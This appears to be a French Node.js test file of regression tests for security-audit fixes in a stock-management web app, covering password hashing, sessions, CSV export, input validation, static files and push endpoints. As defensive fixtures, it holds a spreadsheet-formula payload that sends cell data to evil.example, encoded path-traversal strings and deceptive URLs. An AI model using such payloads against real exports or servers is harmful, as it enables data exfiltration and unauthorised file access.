// Tests de non-régression des correctifs de l'audit de sécurité.
import test, { after } from 'node:test';
import assert from 'node:assert/strict';
import { createHash, randomBytes, scryptSync } from 'node:crypto';
import { createApp } from '../src/server.js';
import { creerComptes } from '../src/seed.js';
import { hacher, verifier, doitEtreRehache, verifierRegle } from '../src/motdepasse.js';
import { baseVide, fermerBase, avecCle } from './helpers.js';

after(fermerBase);
const J = { 'Content-Type': 'application/json' };
const sha = (t) => createHash('sha256').update(t).digest('hex');
const UA_MOBILE = 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15';

async function demarre() {
  const db = await baseVide();
  await creerComptes(db, { super_admin: 'Super-Mdp-12345', admin: 'Admin-Mdp-12345' });
  const prest = await db.insert("INSERT INTO prestataires(nom) VALUES ('ALPHA')");
  const app = createApp(db, { trustProxy: false, pushOptions: {} });
  await new Promise((r) => app.server.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${app.server.address().port}`;
  const login = async (email, mdp, appareil) => {
    const r = await fetch(base + '/api/login', { method: 'POST', headers: { ...J, ...(appareil ? { 'User-Agent': appareil } : {}) }, body: JSON.stringify({ email, mot_de_passe: mdp }) });
    const brut = (r.headers.get('set-cookie') || '').split(';')[0];
    return { status: r.status, cookie: brut, jeton: brut.replace('sid=', '') };
  };
  const api = (cookie) => async (path, method = 'GET', body) => {
    const r = await fetch(base + '/api' + path, { method, headers: { ...J, cookie }, body: body === undefined ? undefined : JSON.stringify(avecCle(body)) });
    const texte = await r.text(); let data = null; try { data = JSON.parse(texte); } catch { data = texte; }
    return { status: r.status, data, headers: r.headers };
  };
  return { db, app, base, prest, login, api, fin: () => { app.server.closeAllConnections(); app.server.close(); } };
}

test('mots de passe : scrypt asynchrone, ancien format accepté puis durci, règles de longueur', async () => {
  const h = await hacher('Un-Bon-Mot-De-Passe');
  assert.match(h, /^scrypt\$32768\$8\$1\$[0-9a-f]{32}\$[0-9a-f]{64}$/);
  assert.equal(await verifier('Un-Bon-Mot-De-Passe', h), true);
  assert.equal(await verifier('autre', h), false);
  assert.equal(await verifier('x'.repeat(201), h), false);                  // longueur bornée
  assert.equal(await verifier('x', 'format-invalide'), false);
  assert.equal(doitEtreRehache(h), false);
  const sel = randomBytes(16), ancien = `scrypt$${sel.toString('hex')}$${scryptSync('Ancien-Mot-De-Passe', sel, 32).toString('hex')}`;
  assert.equal(await verifier('Ancien-Mot-De-Passe', ancien), true);          // les comptes existants continuent de fonctionner
  assert.equal(doitEtreRehache(ancien), true);
  assert.ok(verifierRegle('court') && verifierRegle('x'.repeat(201)) && !verifierRegle('1234567890'));
});

test('jeton de session : seule son empreinte SHA-256 est en base ; connexion avec un ancien hachage le durcit', async () => {
  const { db, login, api, fin } = await demarre();
  try {
    const sel = randomBytes(16);
    await db.run('UPDATE users SET pass_hash=? WHERE role=?', `scrypt$${sel.toString('hex')}$${scryptSync('Admin-Mdp-12345', sel, 32).toString('hex')}`, 'admin');
    const l = await login('admin@local.test', 'Admin-Mdp-12345');
    assert.equal(l.status, 200);
    const lignes = await db.all('SELECT token FROM sessions');
    assert.equal(lignes.length, 1);
    assert.notEqual(lignes[0].token, l.jeton);                                // jamais le cookie en clair
    assert.equal(lignes[0].token, sha(l.jeton));
    assert.equal((await api(l.cookie)('/stocks')).status, 200);               // et la session fonctionne
    assert.match((await db.get("SELECT pass_hash FROM users WHERE role='admin'")).pass_hash, /^scrypt\$32768\$/); // hachage durci
    await api(l.cookie)('/logout', 'POST');                                    // se déconnecter avant de se reconnecter sur le même type d'appareil
    assert.equal((await login('admin@local.test', 'Admin-Mdp-12345')).status, 200);
  } finally { fin(); }
});

test('énumération des comptes : un compte inconnu coûte le même travail qu\'un compte connu', async () => {
  const { login, fin } = await demarre();
  try {
    const mesure = async (email) => { const t = []; for (let i = 0; i < 2; i++) { const t0 = performance.now(); await login(email, 'Mauvais-Mot-De-Passe'); t.push(performance.now() - t0); } return Math.min(...t); };
    const connu = await mesure('admin@local.test'), inconnu = await mesure('personne@local.test');
    assert.ok(inconnu > 15, `un compte inconnu répond trop vite (${inconnu.toFixed(1)} ms) : le temps révèle l'existence des comptes`);
    assert.ok(connu / inconnu < 3 && inconnu / connu < 3, `écart de temps : connu ${connu.toFixed(0)} ms, inconnu ${inconnu.toFixed(0)} ms`);
  } finally { fin(); }
});

test('mot de passe changé par le super admin : les sessions ouvertes du compte sont coupées', async () => {
  const { db, login, api, fin } = await demarre();
  try {
    const sup = api((await login('super@local.test', 'Super-Mdp-12345')).cookie);
    const adm = await login('admin@local.test', 'Admin-Mdp-12345'); const A = api(adm.cookie);
    assert.equal((await A('/stocks')).status, 200);
    const id = (await db.get("SELECT id FROM users WHERE role='admin'")).id;
    assert.equal((await sup('/utilisateurs/' + id, 'PATCH', { mot_de_passe: 'Nouveau-Mdp-98765' })).status, 200);
    assert.equal((await A('/stocks')).status, 401);                           // le cookie volé ne sert plus
    assert.equal((await login('admin@local.test', 'Admin-Mdp-12345')).status, 401);
    assert.equal((await login('admin@local.test', 'Nouveau-Mdp-98765')).status, 200);
    assert.equal((await sup('/utilisateurs/' + id, 'PATCH', { mot_de_passe: 'court' })).status, 400);
  } finally { fin(); }
});

test('changer SON mot de passe : ancien exigé, essais limités, autres appareils déconnectés', async () => {
  const { db, login, api, fin } = await demarre();
  try {
    // « b » simule un second appareil D'UN AUTRE TYPE (mobile) : un même compte ne tolère qu'un ordinateur ET qu'un mobile à la fois.
    const a = await login('admin@local.test', 'Admin-Mdp-12345'), b = await login('admin@local.test', 'Admin-Mdp-12345', UA_MOBILE);
    const A = api(a.cookie), B = api(b.cookie);
    assert.equal((await A('/me/mot-de-passe', 'POST', { actuel: 'faux', nouveau: 'Tout-Nouveau-1234' })).status, 403);
    assert.equal((await A('/me/mot-de-passe', 'POST', { actuel: 'Admin-Mdp-12345', nouveau: 'court' })).status, 400);
    assert.equal((await A('/me/mot-de-passe', 'POST', { actuel: 'Admin-Mdp-12345', nouveau: 'Admin-Mdp-12345' })).status, 400);
    assert.equal((await A('/me/mot-de-passe', 'POST', { actuel: 'Admin-Mdp-12345', nouveau: 'Tout-Nouveau-1234' })).status, 200);
    assert.equal((await A('/stocks')).status, 200);                           // la session qui change le mot de passe reste ouverte
    assert.equal((await B('/stocks')).status, 401);                           // l'autre appareil est déconnecté
    assert.equal((await login('admin@local.test', 'Admin-Mdp-12345')).status, 401);
    // le mobile est libre à nouveau (B déconnecté) ; l'ordinateur (A) reste occupé pendant tout le test
    const reconnexionMobile = await login('admin@local.test', 'Tout-Nouveau-1234', UA_MOBILE);
    assert.equal(reconnexionMobile.status, 200);
    await api(reconnexionMobile.cookie)('/logout', 'POST');
    const actions = (await db.all('SELECT action FROM audit')).map((x) => x.action);
    assert.ok(actions.includes('MOT_DE_PASSE_ECHEC') && actions.includes('MOT_DE_PASSE_CHANGE'));
    const c = await login('admin@local.test', 'Tout-Nouveau-1234', UA_MOBILE); const C = api(c.cookie);
    for (let i = 0; i < 5; i++) await C('/me/mot-de-passe', 'POST', { actuel: 'faux', nouveau: 'Encore-Un-Autre-12' });
    assert.equal((await C('/me/mot-de-passe', 'POST', { actuel: 'Tout-Nouveau-1234', nouveau: 'Encore-Un-Autre-12' })).status, 429); // session volée : pas de devinette illimitée
    assert.equal((await fetch(fin.base ?? 'http://x').catch(() => ({ status: 0 }))).status, 0);
  } finally { fin(); }
});

test('flux temps réel : coupé à la déconnexion', async () => {
  const { login, base, fin } = await demarre();
  try {
    const l = await login('admin@local.test', 'Admin-Mdp-12345');
    const ctrl = new AbortController();
    const res = await fetch(base + '/api/events', { headers: { cookie: l.cookie }, signal: ctrl.signal });
    const lecteur = res.body.getReader(); await lecteur.read();               // « retry: 2000 »
    const fini = lecteur.read().then(({ done }) => done, () => true);
    await fetch(base + '/api/logout', { method: 'POST', headers: { cookie: l.cookie } });
    const coupe = await Promise.race([fini, new Promise((r) => setTimeout(() => r('toujours ouvert'), 2500))]);
    ctrl.abort();
    assert.equal(coupe, true);
  } finally { fin(); }
});

test('export CSV : les formules Excel sont neutralisées, les nombres restent des nombres', async () => {
  const { login, api, prest, base, fin } = await demarre();
  try {
    const l = await login('admin@local.test', 'Admin-Mdp-12345'); const A = api(l.cookie);
    await A('/ravitaillements', 'POST', { prestataire_id: prest, quantite: 20, source: 'EXTERNE' });
    await A('/implantations', 'POST', { prestataire_id: prest, quantite: 3, commentaire: '=HYPERLINK("http://evil.example/?x="&A1;"clic")' });
    await A('/implantations', 'POST', { prestataire_id: prest, quantite: 1, commentaire: '+1+1', cle: 'csv-test-z1' });
    await A('/implantations', 'POST', { prestataire_id: prest, quantite: 1, commentaire: '@SUM(1)', cle: 'csv-test-z2' });
    const csv = await (await fetch(base + '/api/export/historique.csv', { headers: { cookie: l.cookie } })).text();
    assert.doesNotMatch(csv, /"=HYPERLINK/);
    assert.match(csv, /"'=HYPERLINK/);
    assert.match(csv, /"'\+1\+1"/); assert.match(csv, /"'@SUM\(1\)"/);
    assert.match(csv, /;"-3";"20";"17";/);                                    // variation négative : nombre, pas de préfixe
  } finally { fin(); }
});

test('entrées : rôle « __proto__ », quantités et textes démesurés, corps non objet -> refus propres (jamais 500)', async () => {
  const { login, api, prest, base, fin } = await demarre();
  try {
    const S = api((await login('super@local.test', 'Super-Mdp-12345')).cookie), A = api((await login('admin@local.test', 'Admin-Mdp-12345')).cookie);
    const refus = async (promesse, nom) => assert.equal((await promesse).status, 400, nom);
    for (const role of ['__proto__', 'constructor', 'toString', 'hasOwnProperty']) {
      await refus(S('/utilisateurs', 'POST', { nom: 'p', email: 'p@x.yz', role, mot_de_passe: '1234567890' }), 'création, rôle ' + role);
      await refus(S('/utilisateurs/2', 'PATCH', { role }), 'modification, rôle ' + role);
    }
    await refus(S('/utilisateurs', 'POST', { nom: 'p', email: 'pas-un-email', role: 'admin', mot_de_passe: '1234567890' }), 'e-mail invalide');
    await refus(A('/ravitaillements', 'POST', { prestataire_id: prest, quantite: 3_000_000_000, source: 'EXTERNE' }), 'quantité 3 milliards');
    await refus(A('/ravitaillements', 'POST', { prestataire_id: prest, quantite: 1_000_001, source: 'EXTERNE' }), 'quantité au-dessus du maximum');
    await refus(A('/ravitaillements', 'POST', { prestataire_id: prest, quantite: 5, source: 'EXTERNE', commentaire: 'x'.repeat(501) }), 'commentaire trop long');
    await refus(A('/prets', 'POST', { beneficiaire: 'B'.repeat(101), activite: 'Derco', quantite: 1, source: 'AUTRE' }), 'bénéficiaire trop long');
    await refus(A('/odoo', 'POST', { valeur: 10, date_releve: '2026-01-01', heure_releve: 'pas-une-heure' }), 'heure invalide');
    await refus(S('/prestataires', 'POST', { nom: 'N'.repeat(61) }), 'nom de prestataire trop long');
    for (const corps of ['null', '[]', '5', '"x"']) {
      const r = await fetch(base + '/api/login', { method: 'POST', headers: J, body: corps });
      assert.equal(r.status, 401, `corps ${corps}`);
    }
  } finally { fin(); }
});

test('fichiers statiques : dossiers et traversées refusés ; en-têtes COOP/CORP', async () => {
  const { base, fin } = await demarre();
  try {
    for (const p of ['/icons', '/%2e%2e/package.json', '/..%2fpackage.json', '/%5c..%5cpackage.json', '/src/server.js', '/public-secret/x'])
      assert.equal((await fetch(base + p)).status, 404, p);
    const r = await fetch(base + '/');
    assert.equal(r.status, 200);
    assert.equal(r.headers.get('cross-origin-opener-policy'), 'same-origin');
    assert.equal(r.headers.get('cross-origin-resource-policy'), 'same-origin');
    assert.equal(r.headers.get('x-frame-options'), 'DENY');
  } finally { fin(); }
});

test('notifications : adresses ambiguës refusées (contrôle et envoi doivent lire la même adresse)', async () => {
  const { login, api, fin } = await demarre();
  try {
    const A = api((await login('admin@local.test', 'Admin-Mdp-12345')).cookie);
    for (const endpoint of ['https://fcm.googleapis.com\\@evil.example/x', 'https://u:p@fcm.googleapis.com/x', 'https://fcm.googleapis.com/x y', 'https://evil.example/fcm.googleapis.com'])
      assert.equal((await A('/push/abonner', 'POST', { subscription: { endpoint, keys: { p256dh: 'a', auth: 'b' } } })).status, 400, endpoint);
    assert.equal((await A('/push/abonner', 'POST', { subscription: { endpoint: 'https://fcm.googleapis.com/fcm/send/abc:def', keys: { p256dh: 'a', auth: 'b' } } })).status, 200);
  } finally { fin(); }
});

test('connexions simultanées : un ordinateur ET un mobile tolérés, jamais deux appareils du même type', async () => {
  const { db, login, api, fin } = await demarre();
  try {
    const pc1 = await login('admin@local.test', 'Admin-Mdp-12345');
    assert.equal(pc1.status, 200);
    // un deuxième ordinateur pendant que le premier est toujours connecté : refusé
    const pc2 = await login('admin@local.test', 'Admin-Mdp-12345');
    assert.equal(pc2.status, 409);
    assert.equal(pc2.cookie, '');
    const bloc = await db.get("SELECT * FROM connexions WHERE evenement='BLOQUE' AND email='admin@local.test' ORDER BY id DESC LIMIT 1");
    assert.match(bloc.detail, /déjà connecté sur un ordinateur/);
    // le premier ordinateur reste utilisable
    assert.equal((await api(pc1.cookie)('/stocks')).status, 200);
    // un mobile en plus de l'ordinateur : toléré
    const mobile = await login('admin@local.test', 'Admin-Mdp-12345', UA_MOBILE);
    assert.equal(mobile.status, 200);
    assert.equal((await api(mobile.cookie)('/stocks')).status, 200);
    assert.equal((await api(pc1.cookie)('/stocks')).status, 200);             // toujours actif
    // un second mobile : refusé lui aussi
    const mobile2 = await login('admin@local.test', 'Admin-Mdp-12345', UA_MOBILE);
    assert.equal(mobile2.status, 409);
    // après déconnexion de l'ordinateur, un nouvel ordinateur peut se connecter
    await api(pc1.cookie)('/logout', 'POST');
    const pc3 = await login('admin@local.test', 'Admin-Mdp-12345');
    assert.equal(pc3.status, 200);
    // un compte différent n'est jamais concerné par les sessions de l'admin
    assert.equal((await login('super@local.test', 'Super-Mdp-12345')).status, 200);
  } finally { fin(); }
});

test('maintenance : sessions expirées et journal de connexions de plus de 13 mois supprimés', async () => {
  const { db, app, fin } = await demarre();
  try {
    const u = (await db.get('SELECT id FROM users LIMIT 1')).id;
    await db.run('INSERT INTO sessions(token,user_id,expires) VALUES (?,?,?)', 'vieux', u, Date.now() - 1000);
    await db.run('INSERT INTO sessions(token,user_id,expires) VALUES (?,?,?)', 'valide', u, Date.now() + 100000);
    await db.run("INSERT INTO connexions(ts,email,evenement) VALUES (now() - interval '14 months','a@b.c','CONNEXION'), (now(),'a@b.c','CONNEXION')");
    const r = await app.svc.maintenance();
    assert.deepEqual(r, { sessions: 1, connexions: 1 });
    assert.equal((await db.all('SELECT token FROM sessions')).map((x) => x.token).join(), 'valide');
  } finally { fin(); }
});
